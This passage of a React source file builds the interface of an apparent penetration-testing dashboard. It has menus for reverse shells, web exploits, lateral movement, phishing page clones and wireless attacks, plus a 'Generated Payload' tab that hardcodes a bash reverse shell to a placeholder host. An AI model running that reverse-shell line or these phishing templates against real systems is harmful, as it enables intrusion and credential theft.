                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="reverse_tcp">Reverse TCP Shell</SelectItem>
                  <SelectItem value="reverse_http">Reverse HTTP Shell</SelectItem>
                  <SelectItem value="reverse_https">Reverse HTTPS Shell</SelectItem>
                  <SelectItem value="bind_tcp">Bind TCP Shell</SelectItem>
                  <SelectItem value="web_php">PHP Web Shell</SelectItem>
                  <SelectItem value="web_asp">ASP Web Shell</SelectItem>
                  <SelectItem value="web_jsp">JSP Web Shell</SelectItem>
                  <SelectItem value="dll_injection">DLL Injection</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Architecture</label>
              <Select defaultValue="x64">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="x64">x64 (64-bit)</SelectItem>
                  <SelectItem value="x86">x86 (32-bit)</SelectItem>
                  <SelectItem value="arm64">ARM64</SelectItem>
                  <SelectItem value="armle">ARM LE</SelectItem>
                  <SelectItem value="mipsle">MIPS LE</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>
        );

      case 'web-exploit-kit':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Attack Vector</label>
              <Select defaultValue="ssti">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="ssti">Server-Side Template Injection</SelectItem>
                  <SelectItem value="xxe">XML External Entity</SelectItem>
                  <SelectItem value="deser">Deserialization</SelectItem>
                  <SelectItem value="smuggling">HTTP Smuggling</SelectItem>
                  <SelectItem value="ssrf">Server-Side Request Forgery</SelectItem>
                  <SelectItem value="sqli">SQL Injection</SelectItem>
                  <SelectItem value="xpath">XPath Injection</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Template Engine</label>
              <Select defaultValue="jinja2">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="jinja2">Jinja2 (Python)</SelectItem>
                  <SelectItem value="twig">Twig (PHP)</SelectItem>
                  <SelectItem value="freemarker">FreeMarker (Java)</SelectItem>
                  <SelectItem value="velocity">Velocity (Java)</SelectItem>
                  <SelectItem value="erb">ERB (Ruby)</SelectItem>
                  <SelectItem value="mustache">Mustache</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>
        );

      case 'privesc-toolkit':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Target OS</label>
              <Select defaultValue="linux">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="linux">Linux</SelectItem>
                  <SelectItem value="windows">Windows</SelectItem>
                  <SelectItem value="both">Both (Auto-detect)</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Check Depth</label>
              <Select defaultValue="comprehensive">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="quick">Quick Scan (Basic)</SelectItem>
                  <SelectItem value="standard">Standard (Recommended)</SelectItem>
                  <SelectItem value="comprehensive">Comprehensive (All Checks)</SelectItem>
                  <SelectItem value="nuclear">Nuclear Option (Everything)</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>
        );

      case 'lateral-movement':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Attack Technique</label>
              <Select defaultValue="pth">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="pth">Pass-the-Hash (PtH)</SelectItem>
                  <SelectItem value="ptt">Pass-the-Ticket (PtT)</SelectItem>
                  <SelectItem value="kerberoasting">Kerberoasting</SelectItem>
                  <SelectItem value="asrep-roast">AS-REP Roasting</SelectItem>
                  <SelectItem value="dcsync">DCSync</SelectItem>
                  <SelectItem value="golden-ticket">Golden Ticket</SelectItem>
                  <SelectItem value="silver-ticket">Silver Ticket</SelectItem>
                  <SelectItem value="skeleton-key">Skeleton Key</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Domain Controller</label>
              <Input
                placeholder="dc01.domain.local or IP"
                className="bg-gray-900 border-gray-700 text-white placeholder:text-gray-600"
              />
            </div>
          </div>
        );

      case 'credential-harvester':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Attack Template</label>
              <Select defaultValue="office365">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="office365">Office 365 Login Clone</SelectItem>
                  <SelectItem value="gmail">Gmail Phishing Page</SelectItem>
                  <SelectItem value="outlook">Outlook Web Access</SelectItem>
                  <SelectItem value="vpn">Corporate VPN Portal</SelectItem>
                  <SelectItem value="wifi">WiFi Captive Portal</SelectItem>
                  <SelectItem value="custom">Custom Template</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Server Port</label>
              <Input
                type="number"
                defaultValue="80"
                className="bg-gray-900 border-gray-700 text-white"
              />
            </div>
          </div>
        );

      case 'network-attacks':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Attack Type</label>
              <Select defaultValue="arp-spoof">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="arp-spoof">ARP Spoofing</SelectItem>
                  <SelectItem value="dns-poison">DNS Poisoning</SelectItem>
                  <SelectItem value="mitm">MITM Proxy</SelectItem>
                  <SelectItem value="vlan-hop">VLAN Hopping</SelectItem>
                  <SelectItem value="stp-manipulation">STP Manipulation</SelectItem>
                  <SelectItem value="dhcp-starvation">DHCP Starvation</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Gateway IP</label>
              <Input
                placeholder="192.168.1.1"
                className="bg-gray-900 border-gray-700 text-white placeholder:text-gray-600"
              />
            </div>
          </div>
        );

      case 'crypto-attacks':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Crack Mode</label>
              <Select defaultValue="hash-crack">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="hash-crack">Hash Cracking</SelectItem>
                  <SelectItem value="rsa-attack">RSA Cryptanalysis</SelectItem>
                  <SelectItem value="padding-oracle">Padding Oracle</SelectItem>
                  <SelectItem value="side-channel">Side-Channel Analysis</SelectItem>
                  <SelectItem value="rainbow-table">Rainbow Table Lookup</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Hash Type</label>
              <Select defaultValue="ntlm">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="md5">MD5</SelectItem>
                  <SelectItem value="sha1">SHA-1</SelectItem>
                  <SelectItem value="sha256">SHA-256</SelectItem>
                  <SelectItem value="sha512">SHA-512</SelectItem>
                  <SelectItem value="ntlm">NTLM</SelectItem>
                  <SelectItem value="lm">LM</SelectItem>
                  <SelectItem value="bcrypt">bcrypt</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>
        );

      case 'wireless-hacking':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Wireless Attack</label>
              <Select defaultValue="wpa-handshake">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="wpa-handshake">WPA Handshake Capture</SelectItem>
                  <SelectItem value="wps-pin">WPS Pin Attack</SelectItem>
                  <SelectItem value="evil-twin">Evil Twin AP</SelectItem>
                  <SelectItem value="deauth">Deauthentication Attack</SelectItem>
                  <SelectItem value="ble-attack">BLE Exploitation</SelectItem>
                  <SelectItem value="rfid-cloning">RFID Cloning</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Interface</label>
              <Select defaultValue="wlan0mon">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="wlan0mon">wlan0mon (Monitor Mode)</SelectItem>
                  <SelectItem value="wlan1mon">wlan1mon (5GHz)</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>
        );

      default:
        return null;
    }
  };

  return (
    <div className="fixed inset-0 z-50 bg-black/90 backdrop-blur-sm flex items-center justify-center p-4">
      <div className="w-full max-w-6xl max-h-[90vh] bg-gradient-to-br from-[#111827] to-[#0a0e17] rounded-xl border border-gray-700 shadow-2xl overflow-hidden flex flex-col">
        {/* Panel Header */}
        <div className="flex items-center justify-between px-6 py-4 bg-[#0d1117] border-b border-gray-700">
          <div className="flex items-center gap-4">
            <div className="p-2.5 rounded-lg bg-red-500/20">
              <Icon className="w-6 h-6 text-red-400" />
            </div>
            <div>
              <h2 className="text-xl font-bold text-white">{tool.name}</h2>
              <div className="flex items-center gap-3 mt-1">
                <StatusIndicator status={tool.status} />
                <span className="text-xs text-gray-500">Port :{tool.port}</span>
                <span className="text-xs text-gray-500">v{tool.version}</span>
                <Badge variant="outline" className={`text-[10px] ${getDangerColor(tool.dangerLevel)}`}>
                  {tool.dangerLevel.toUpperCase()}
                </Badge>
              </div>
            </div>
          </div>
          <div className="flex items-center gap-2">
            <Button variant="ghost" size="sm" className="text-gray-400 hover:text-white">
              <Maximize2 className="w-4 h-4" />
            </Button>
            <Button variant="ghost" size="sm" onClick={onClose} className="text-gray-400 hover:text-white">
              <X className="w-5 h-5" />
            </Button>
          </div>
        </div>

        {/* Panel Content */}
        <div className="flex-1 flex overflow-hidden">
          {/* Left Sidebar - Configuration */}
          <div className="w-80 border-r border-gray-700 p-4 overflow-y-auto">
            <h3 className="text-sm font-semibold text-white uppercase tracking-wider mb-4">Configuration</h3>
            
            {/* Target Input */}
            <div className="mb-4">
              <label className="text-xs text-gray-400 mb-1.5 block">Target</label>
              <Input
                value={targetInput}
                onChange={(e) => setTargetInput(e.target.value)}
                placeholder="IP, URL, or hostname..."
                className="bg-gray-900 border-gray-700 text-white placeholder:text-gray-600"
              />
            </div>

            {/* Tool Specific Options */}
            {getToolSpecificOptions()}

            {/* Common Options */}
            <div className="mt-4 space-y-4">
              <div>
                <label className="text-xs text-gray-400 mb-1.5 block">Payload Encoding</label>
                <Select value={encoding} onValueChange={setEncoding}>
                  <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                    <SelectValue />
                  </SelectTrigger>
                  <SelectContent className="bg-gray-900 border-gray-700">
                    <SelectItem value="none">None (Raw)</SelectItem>
                    <SelectItem value="base64">Base64</SelectItem>
                    <SelectItem value="hex">Hex Encode</SelectItem>
                    <SelectItem value="url">URL Encode</SelectItem>
                    <SelectItem value="alpha">Alpha Numeric</SelectItem>
                    <SelectItem value="unicode">Unicode</SelectItem>
                  </SelectContent>
                </Select>
              </div>

              <div>
                <label className="text-xs text-gray-400 mb-1.5 flex justify-between">
                  <span>Timeout ({timeout}s)</span>
                </label>
                <Slider
                  value={[timeout]}
                  onValueChange={(val) => setTimeoutVal(val[0])}
                  min={30}
                  max={3600}
                  step={30}
                  className="py-2"
                />
              </div>

              {/* Advanced Options Toggle */}
              <button
                onClick={() => setShowAdvanced(!showAdvanced)}
                className="flex items-center gap-2 text-xs text-gray-400 hover:text-white transition-colors"
              >
                {showAdvanced ? <ChevronDown className="w-3 h-3" /> : <ChevronRight className="w-3 h-3" />}
                Advanced Options
              </button>

              {showAdvanced && (
                <div className="pl-4 space-y-3 border-l border-gray-700">
                  <div className="flex items-center justify-between">
                    <span className="text-xs text-gray-400">Verbose Output</span>
                    <Switch defaultChecked />
                  </div>
                  <div className="flex items-center justify-between">
                    <span className="text-xs text-gray-400">Stealth Mode</span>
                    <Switch />
                  </div>
                  <div className="flex items-center justify-between">
                    <span className="text-xs text-gray-400">Randomize Delays</span>
                    <Switch defaultChecked />
                  </div>
                  <div>
                    <label className="text-xs text-gray-400 mb-1 block">User-Agent</label>
                    <Select defaultValue="random">
                      <SelectTrigger className="bg-gray-900 border-gray-700 text-white text-xs h-8">
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent className="bg-gray-900 border-gray-700">
                        <SelectItem value="random">Random</SelectItem>
                        <SelectItem value="chrome">Chrome Latest</SelectItem>
                        <SelectItem value="firefox">Firefox Latest</SelectItem>
                        <SelectItem value="custom">Custom...</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>
              )}
            </div>

            {/* Action Buttons */}
            <div className="mt-6 space-y-2">
              <Button
                className="w-full bg-red-600 hover:bg-red-700 text-white gap-2"
                disabled={!targetInput || !!currentOp}
                onClick={() => targetInput && onStartOperation(tool.id, targetInput)}
              >
                {currentOp ? (
                  <>
                    <Pause className="w-4 h-4" />
                    Running...
                  </>
                ) : (
                  <>
                    <Play className="w-4 h-4" />
                    Launch Attack
                  </>
                )}
              </Button>
              <Button variant="outline" className="w-full border-gray-700 text-gray-400 hover:text-white hover:border-gray-600 gap-2">
                <Save className="w-4 h-4" />
                Save Configuration
              </Button>
            </div>
          </div>

          {/* Main Content Area */}
          <div className="flex-1 flex flex-col overflow-hidden">
            {/* Tabs */}
            <Tabs value={activeTab} onValueChange={setActiveTab} className="flex-1 flex flex-col">
              <div className="px-4 pt-4">
                <TabsList className="bg-gray-900 border-gray-700">
                  <TabsTrigger value="console" className="data-[state=active]:bg-red-600 data-[state=active]:text-white">
                    <Terminal className="w-4 h-4 mr-1.5" />
                    Console
                  </TabsTrigger>
                  <TabsTrigger value="results" className="data-[state=active]:bg-red-600 data-[state=active]:text-white">
                    <FileWarning className="w-4 h-4 mr-1.5" />
                    Results
                  </TabsTrigger>
                  <TabsTrigger value="history" className="data-[state=active]:bg-red-600 data-[state=active]:text-white">
                    <Clock className="w-4 h-4 mr-1.5" />
                    History
                  </TabsTrigger>
                  <TabsTrigger value="payload" className="data-[state=active]:bg-red-600 data-[state=active]:text-white">
                    <Code className="w-4 h-4 mr-1.5" />
                    Generated Payload
                  </TabsTrigger>
                </TabsList>
              </div>

              {/* Tab Content */}
              <div className="flex-1 p-4 overflow-hidden">
                <TabsContent value="console" className="h-full mt-0">
                  {currentOp ? (
                    <TerminalConsole
                      output={currentOp.results || []}
                      title={`${tool.name} - Live Output`}
                      maxHeight="100%"
                    />
                  ) : (
                    <div className="h-full flex items-center justify-center text-gray-500">
                      <div className="text-center">
                        <Terminal className="w-12 h-12 mx-auto mb-3 opacity-50" />
                        <p>Configure options and launch an attack to see output here</p>
                      </div>
                    </div>
                  )}
                </TabsContent>

                <TabsContent value="results" className="h-full mt-0">
                  <ScrollArea className="h-full">
                    <div className="space-y-3">
                      {SAMPLE_FINDINGS.map((finding) => (
                        <Card key={finding.id} className="bg-gray-900/50 border-gray-800">
                          <CardContent className="p-4">
                            <div className="flex items-start justify-between mb-2">
                              <div className="flex items-center gap-2">
                                <Badge className={`text-xs ${getSeverityColor(finding.severity)}`}>
                                  {finding.severity.toUpperCase()}
                                </Badge>
                                {finding.cve && (
                                  <code className="text-xs text-orange-400 bg-orange-400/10 px-1.5 py-0.5 rounded">
                                    {finding.cve}
                                  </code>
                                )}
                                {finding.cvss && (
                                  <span className="text-xs text-gray-400">
                                    CVSS: {finding.cvss}
                                  </span>
                                )}
                              </div>
                              <Button variant="ghost" size="sm" className="h-6 w-6 p-0 text-gray-400">
                                <Copy className="w-3 h-3" />
                              </Button>
                            </div>
                            <h4 className="font-semibold text-white text-sm mb-1">{finding.title}</h4>
                            <p className="text-xs text-gray-400 mb-2">{finding.description}</p>
                            {finding.remediation && (
                              <div className="bg-blue-500/10 border border-blue-500/30 rounded p-2">
                                <p className="text-xs text-blue-300">
                                  <strong>Remediation:</strong> {finding.remediation}
                                </p>
                              </div>
                            )}
                          </CardContent>
                        </Card>
                      ))}
                    </div>
                  </ScrollArea>
                </TabsContent>

                <TabsContent value="history" className="h-full mt-0">
                  <ScrollArea className="h-full">
                    <div className="space-y-2">
                      {toolOperations.length > 0 ? (
                        toolOperations.map((op) => (
                          <Card key={op.id} className="bg-gray-900/50 border-gray-800">
                            <CardContent className="p-3">
                              <div className="flex items-center justify-between">
                                <div className="flex items-center gap-3">
                                  <Badge className={`text-xs ${getOperationStatusColor(op.status)}`}>
                                    {op.status}
                                  </Badge>
                                  <div>
                                    <p className="text-sm text-white font-medium">{op.target}</p>
                                    <p className="text-xs text-gray-500">
                                      {new Date(op.startTime).toLocaleString()}
                                    </p>
                                  </div>
                                </div>
                                <div className="flex items-center gap-2">
                                  {op.status === 'running' && (
                                    <Progress value={op.progress} className="w-20 h-1.5" />
                                  )}
                                  <Button variant="ghost" size="sm" className="h-6 w-6 p-0 text-gray-400">
                                    <Eye className="w-3 h-3" />
                                  </Button>
                                </div>
                              </div>
                            </CardContent>
                          </Card>
                        ))
                      ) : (
                        <div className="text-center text-gray-500 py-8">
                          <Clock className="w-8 h-8 mx-auto mb-2 opacity-50" />
                          <p>No operation history yet</p>
                        </div>
                      )}
                    </div>
                  </ScrollArea>
                </TabsContent>

                <TabsContent value="payload" className="h-full mt-0">
                  <div className="h-full flex flex-col">
                    <div className="flex items-center justify-between mb-3">
                      <span className="text-sm text-gray-400">Generated Payload</span>
                      <div className="flex gap-2">
                        <Button variant="outline" size="sm" className="h-7 text-xs border-gray-700 text-gray-400">
                          <Copy className="w-3 h-3 mr-1" />
                          Copy
                        </Button>
                        <Button variant="outline" size="sm" className="h-7 text-xs border-gray-700 text-gray-400">
                          <Download className="w-3 h-3 mr-1" />
                          Download
                        </Button>
                      </div>
                    </div>
                    <Textarea
                      readOnly
                      value={`#!/bin/bash\n# Auto-generated payload by ${tool.name}\n# Timestamp: ${new Date().toISOString()}\n# Target: ${targetInput || 'Not specified'}\n\nbash -i >& /dev/tcp/YOUR_IP/4444 0>&1`}
                      className="flex-1 bg-[#0d1117] border-gray-700 text-green-400 font-mono text-xs resize-none"
                    />
                  </div>
                </TabsContent>
              </div>
            </Tabs>
          </div>
        </div>
      </div>
    </div>
  );
}

// Quick Attacks Panel Component
interface QuickAttacksPanelProps {
  attacks: QuickAttack[];
  onLaunch: (attackId: string) => void;
}

function QuickAttacksPanel({ attacks, onLaunch }: QuickAttacksPanelProps) {
  return (
    <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
      {attacks.map((attack) => {
        const Icon = attack.icon;
        return (
          <Card
            key={attack.id}
            className="
              bg-gradient-to-br from-[#111827] to-[#0a0e17]
              border border-gray-700/50 hover:border-red-500/50
              transition-all duration-300 hover:shadow-lg hover:shadow-red-500/10
              cursor-pointer group overflow-hidden
            "
            onClick={() => onLaunch(attack.id)}
          >
            <CardContent className="p-4">
              <div className="flex items-start gap-3 mb-3">
                <div className="p-2.5 rounded-lg bg-gradient-to-br from-red-500/20 to-orange-500/20 group-hover:from-red-500/30 group-hover:to-orange-500/30 transition-colors">
                  <Icon className="w-5 h-5 text-red-400" />
                </div>
                <div className="flex-1">
                  <h4 className="font-semibold text-white text-sm group-hover:text-red-400 transition-colors">
                    {attack.name}
                  </h4>
                  <div className="flex items-center gap-2 mt-1">
                    <Badge variant="outline" className={`text-[10px] ${getDangerColor(attack.dangerLevel)}`}>
                      {attack.dangerLevel}
                    </Badge>
                    <span className="text-[10px] text-gray-500 flex items-center gap-1">
                      <Clock className="w-3 h-3" />
                      {attack.estimatedTime}
                    </span>
                  </div>
                </div>
              </div>
              
              <p className="text-xs text-gray-400 mb-3 line-clamp-2">{attack.description}</p>
              
              <div className="flex flex-wrap gap-1">
                {attack.tools.map((toolId) => {
                  const tool = TOOLS_DATA.find((t) => t.id === toolId);
                  return tool ? (
                    <Badge key={toolId} variant="secondary" className="text-[10px] bg-gray-800 text-gray-400">
                      {tool.name.split(' ')[0]}
                    </Badge>
                  ) : null;
                })}
              </div>

              <Button
                size="sm"
                variant="outline"
                className="w-full mt-3 border-red-500/30 text-red-400 hover:bg-red-500/10 hover:border-red-500 text-xs h-7"
              >
                <Zap className="w-3 h-3 mr-1" />
                Execute Chain
              </Button>
            </CardContent>
          </Card>
        );
      })}
    </div>
  );
}

// Operations Dashboard Component
interface OperationsDashboardProps {
  operations: Operation[];
  onStopOperation: (operationId: string) => void;
}

function OperationsDashboard({ operations, onStopOperation }: OperationsDashboardProps) {
  const runningOps = operations.filter((op) => op.status === 'running');
  const completedOps = operations.filter((op) => op.status === 'completed');
  const failedOps = operations.filter((op) => op.status === 'failed');

  const successRate = operations.length > 0
    ? Math.round((completedOps.length / (operations.length - runningOps.length)) * 100)
    : 0;

  return (
    <div className="space-y-6">
      {/* Stats Cards */}
      <div className="grid grid-cols-2 md:grid-cols-4 gap-4">
        <Card className="bg-gray-900/50 border-gray-800">
          <CardContent className="p-4">
            <div className="flex items-center gap-3">
              <div className="p-2 rounded-lg bg-blue-500/20">
                <Activity className="w-5 h-5 text-blue-400" />
              </div>
              <div>
                <p className="text-2xl font-bold text-white">{operations.length}</p>
                <p className="text-xs text-gray-500">Total Operations</p>
              </div>
            </div>
          </CardContent>
        </Card>

        <Card className="bg-gray-900/50 border-gray-800">
          <CardContent className="p-4">
            <div className="flex items-center gap-3">
              <div className="p-2 rounded-lg bg-amber-500/20">
                <Clock className="w-5 h-5 text-amber-400" />
              </div>
              <div>
                <p className="text-2xl font-bold text-white">{runningOps.length}</p>
                <p className="text-xs text-gray-500">Running Now</p>
              </div>
            </div>
          </CardContent>
        </Card>

        <Card className="bg-gray-900/50 border-gray-800">
          <CardContent className="p-4">
            <div className="flex items-center gap-3">
              <div className="p-2 rounded-lg bg-green-500/20">
                <CheckCircle2 className="w-5 h-5 text-green-400" />
              </div>
              <div>
                <p className="text-2xl font-bold text-white">{completedOps.length}</p>
                <p className="text-xs text-gray-500">Completed</p>
              </div>
            </div>
          </CardContent>
        </Card>

        <Card className="bg-gray-900/50 border-gray-800">
          <CardContent className="p-4">
            <div className="flex items-center gap-3">
              <div className="p-2 rounded-lg bg-red-500/20">
                <TrendingUp className="w-5 h-5 text-red-400" />
              </div>
              <div>
                <p className="text-2xl font-bold text-white">{successRate}%</p>
                <p className="text-xs text-gray-500">Success Rate</p>
              </div>
            </div>
          </CardContent>
        </Card>
      </div>

      {/* Operations List */}
      <Card className="bg-gray-900/50 border-gray-800">
        <CardHeader className="pb-3">
          <CardTitle className="text-base text-white flex items-center gap-2">
            <List className="w-4 h-4 text-red-400" />
            Active & Recent Operations
          </CardTitle>
        </CardHeader>
        <CardContent>
          <div className="space-y-3">
            {operations.map((op) => (
              <div
                key={op.id}
                className="flex items-center justify-between p-3 rounded-lg bg-gray-800/50 border border-gray-700/50"
              >
                <div className="flex items-center gap-3">
                  <div className={`w-2 h-2 rounded-full ${
                    op.status === 'running' ? 'bg-blue-500 animate-pulse' :
                    op.status === 'completed' ? 'bg-green-500' :
                    op.status === 'failed' ? 'bg-red-500' :
                    'bg-yellow-500'
                  }`} />
                  
                  <div>
                    <div className="flex items-center gap-2">
                      <span className="font-medium text-white text-sm">{op.toolName}</span>
                      <Badge className={`text-[10px] ${getOperationStatusColor(op.status)}`}>
                        {op.status}
                      </Badge>
                    </div>
                    <div className="flex items-center gap-3 mt-0.5">
                      <span className="text-xs text-gray-400">{op.target}</span>
                      <span className="text-xs text-gray-600">
                        Started {formatTimestamp(op.startTime)}
                      </span>
                    </div>
                  </div>
                </div>

                <div className="flex items-center gap-3">
                  {op.status === 'running' && (
                    <div className="flex items-center gap-2">
                      <Progress value={op.progress} className="w-24 h-1.5" />
                      <span className="text-xs text-gray-400 w-10">{op.progress}%</span>
                    </div>
                  )}
                  
                  {op.status === 'running' && (
                    <Button
                      variant="ghost"
                      size="sm"
                      className="h-7 w-7 p-0 text-red-400 hover:text-red-300 hover:bg-red-500/10"
                      onClick={() => onStopOperation(op.id)}
                    >
                      <Square className="w-3.5 h-3.5" />
                    </Button>
                  )}

                  <Button variant="ghost" size="sm" className="h-7 w-7 p-0 text-gray-400 hover:text-white">
                    <Eye className="w-3.5 h-3.5" />
                  </Button>
                </div>
              </div>
            ))}

            {operations.length === 0 && (
              <div className="text-center py-8 text-gray-500">
                <Activity className="w-8 h-8 mx-auto mb-2 opacity-50" />
                <p>No operations recorded yet</p>
              </div>
            )}
          </div>
        </CardContent>
      </Card>
    </div>
  );
}

// Session Management Component
interface SessionManagerProps {
  sessions: Session[];
  onSaveSession: (session: Partial<Session>) => void;
  onLoadSession: (sessionId: string) => void;
  onDeleteSession: (sessionId: string) => void;
}

function SessionManager({ sessions, onSaveSession, onLoadSession, onDeleteSession }: SessionManagerProps) {
  const [sessionName, setSessionName] = useState('');
  const [sessionNotes, setSessionNotes] = useState('');

  return (
    <div className="space-y-6">
      {/* Create New Session */}
      <Card className="bg-gray-900/50 border-gray-800">
        <CardHeader className="pb-3">
          <CardTitle className="text-base text-white flex items-center gap-2">
            <Plus className="w-4 h-4 text-red-400" />
            Create New Session
          </CardTitle>
        </CardHeader>
        <CardContent className="space-y-4">
          <div>
            <label className="text-xs text-gray-400 mb-1.5 block">Session Name</label>
            <Input
              value={sessionName}
              onChange={(e) => setSessionName(e.target.value)}
              placeholder="e.g., Client ABC - Initial Assessment"
              className="bg-gray-900 border-gray-700 text-white placeholder:text-gray-600"
            />
          </div>
          <div>
            <label className="text-xs text-gray-400 mb-1.5 block">Notes</label>
            <Textarea
              value={sessionNotes}
              onChange={(e) => setSessionNotes(e.target.value)}
              placeholder="Add session notes, objectives, scope details..."
              className="bg-gray-900 border-gray-700 text-white placeholder:text-gray-600 min-h-[80px]"
            />
          </div>
          <div className="flex gap-2">
            <Button
              className="bg-red-600 hover:bg-red-700 text-white gap-2"
              disabled={!sessionName}
              onClick={() => {
                onSaveSession({
                  id: generateId(),
                  name: sessionName,
                  notes: sessionNotes,
                  createdAt: new Date().toISOString(),
                  updatedAt: new Date().toISOString(),
                  operations: [],
                  findings: [],
                });
                setSessionName('');
                setSessionNotes('');
              }}
            >
              <Save className="w-4 h-4" />
              Create Session
            </Button>
            <Button variant="outline" className="border-gray-700 text-gray-400 hover:text-white gap-2">
              <Upload className="w-4 h-4" />
              Import Session
            </Button>
          </div>
        </CardContent>
      </Card>

      {/* Saved Sessions */}
      <Card className="bg-gray-900/50 border-gray-800">
        <CardHeader className="pb-3">
          <CardTitle className="text-base text-white flex items-center gap-2">
            <FolderOpen className="w-4 h-4 text-red-400" />
            Saved Sessions
          </CardTitle>
        </CardHeader>
        <CardContent>
          <div className="space-y-3">
            {sessions.map((session) => (
              <div
                key={session.id}
                className="flex items-center justify-between p-4 rounded-lg bg-gray-800/50 border border-gray-700/50"
              >
                <div className="flex-1">
                  <h4 className="font-medium text-white">{session.name}</h4>
                  <div className="flex items-center gap-3 mt-1">
                    <span className="text-xs text-gray-500 flex items-center gap-1">
                      <Calendar className="w-3 h-3" />
                      Created {formatTimestamp(session.createdAt)}
                    </span>
                    <span className="text-xs text-gray-500 flex items-center gap-1">
                      <FileWarning className="w-3 h-3" />
                      {session.operations.length} operations
                    </span>
                    <span className="text-xs text-gray-500 flex items-center gap-1">
                      <AlertTriangle className="w-3 h-3" />
                      {session.findings.length} findings
                    </span>
                  </div>
                  {session.notes && (
                    <p className="text-xs text-gray-400 mt-2 line-clamp-1">{session.notes}</p>
                  )}
                </div>

                <div className="flex items-center gap-2">
                  <Button
                    variant="ghost"
                    size="sm"
                    className="h-8 text-blue-400 hover:text-blue-300 hover:bg-blue-500/10"
                    onClick={() => onLoadSession(session.id)}
                  >
                    <Play className="w-3.5 h-3.5 mr-1" />
                    Load
                  </Button>
                  <Button
                    variant="ghost"
                    size="sm"
                    className="h-8 text-green-400 hover:text-green-300 hover:bg-green-500/10"
                  >
                    <Download className="w-3.5 h-3.5 mr-1" />
                    Export
                  </Button>
                  <Button
                    variant="ghost"
                    size="sm"
                    className="h-8 text-red-400 hover:text-red-300 hover:bg-red-500/10"
                    onClick={() => onDeleteSession(session.id)}
                  >
                    <Trash2 className="w-3.5 h-3.5" />
                  </Button>
                </div>
              </div>
            ))}

            {sessions.length === 0 && (
              <div className="text-center py-8 text-gray-500">
                <FolderOpen className="w-8 h-8 mx-auto mb-2 opacity-50" />
                <p>No saved sessions</p>
                <p className="text-xs mt-1">Create a new session to start tracking your work</p>
              </div>
            )}
          </div>
        </CardContent>
      </Card>
    </div>
  );
}

// Tool Configurations Component
interface ToolConfigsProps {
  listeners: ListenerConfig[];
  settings: GlobalSettings;
  onUpdateSetting: <K extends keyof GlobalSettings>(key: K, value: GlobalSettings[K]) => void;
  onToggleListener: (listenerId: string) => void;
}

function ToolConfigs({ listeners, settings, onUpdateSetting, onToggleListener }: ToolConfigsProps) {
  return (
